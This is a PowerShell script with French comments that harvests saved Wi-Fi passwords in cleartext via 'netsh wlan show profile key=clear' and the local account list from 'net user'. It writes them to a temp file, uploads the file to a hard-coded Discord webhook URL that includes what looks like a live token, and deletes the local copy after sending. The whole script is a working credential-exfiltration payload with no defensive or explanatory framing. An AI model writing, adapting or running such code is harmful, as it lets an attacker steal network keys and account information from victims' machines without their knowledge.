# ==========================================
# Export Wi-Fi + net user -> Discord webhook
# ==========================================

# >>> Mets ici ton webhook (salon Discord > Paramètres > Intégrations > Webhooks)
$webhookUrl = "https://discord.com/api/webhooks/1419397144959389697/Uyg8NTEuIC0iIK7qKipxATSPHT3LflX-hvzeWf6Uj-G0wRFxA2OEoHtm6GFYG-XXRWvb"

# Message accompagnant le fichier
$discordMessage = "Résultats du script sur $env:COMPUTERNAME - $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

# --- 1) Collecte des données ---
$results = @()

# Wi-Fi (selon ton code)
$wifi = netsh wlan show profiles
foreach($i in $wifi){
    if($i.Contains("Profil Tous les utilisateurs")){
        $i = $i.Replace(" ", "")
        $userProfil = $i.Split(":")[1]
        $wifidisplay = netsh wlan show profile $userProfil key=clear
        foreach($j in $wifidisplay){
            if($j.Contains("Contenu de la cl")){
                $cle = $j.Split(":")[1]
                $results += "$userProfil : $cle"
                Write-Host -ForegroundColor White "$userProfil : $cle"
            }
        }
    }
}

# net user
$results += ""
$results += "=== Sortie de 'net user' ==="
$netUser = net user
foreach($line in $netUser){ $results += $line.Trim() }

# --- 2) Sauvegarde dans un fichier temporaire ---
$timestamp = [DateTime]::Now.ToString("yyyyMMdd_HHmmss")
$baseName  = "wifi_and_netuser_$($env:COMPUTERNAME)_$timestamp.txt"
$tempPath  = Join-Path $env:TEMP $baseName
$results | Out-File -FilePath $tempPath -Encoding utf8

# --- 3) Envoi via Discord Webhook ---
try {
    Add-Type -AssemblyName System.Net.Http

    $client    = New-Object System.Net.Http.HttpClient
    $multipart = New-Object System.Net.Http.MultipartFormDataContent

    # Ajoute le message texte
    $multipart.Add((New-Object System.Net.Http.StringContent($discordMessage)), "content")

    # Ajoute le fichier
    $fileStream = [System.IO.File]::OpenRead($tempPath)
    $fileContent = New-Object System.Net.Http.StreamContent($fileStream)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $multipart.Add($fileContent, "file", [System.IO.Path]::GetFileName($tempPath))

    $response = $client.PostAsync($webhookUrl, $multipart).Result

    $fileStream.Close()
    $multipart.Dispose()
    $client.Dispose()

    if ($response.IsSuccessStatusCode) {
        Write-Host "✅ Fichier envoyé avec succès sur Discord" -ForegroundColor Green
        Remove-Item $tempPath -Force
    } else {
        $errText = $response.Content.ReadAsStringAsync().Result
        Write-Host "❌ Erreur lors de l'envoi Discord : $($response.StatusCode) - $errText" -ForegroundColor Red
        Write-Host "⚠️ Le fichier est conservé ici : $tempPath"
    }
}
catch {
    Write-Host "❌ Exception webhook Discord : $($_.Exception.Message)" -ForegroundColor Red
    Write-Host "⚠️ Le fichier est conservé ici : $tempPath"
}
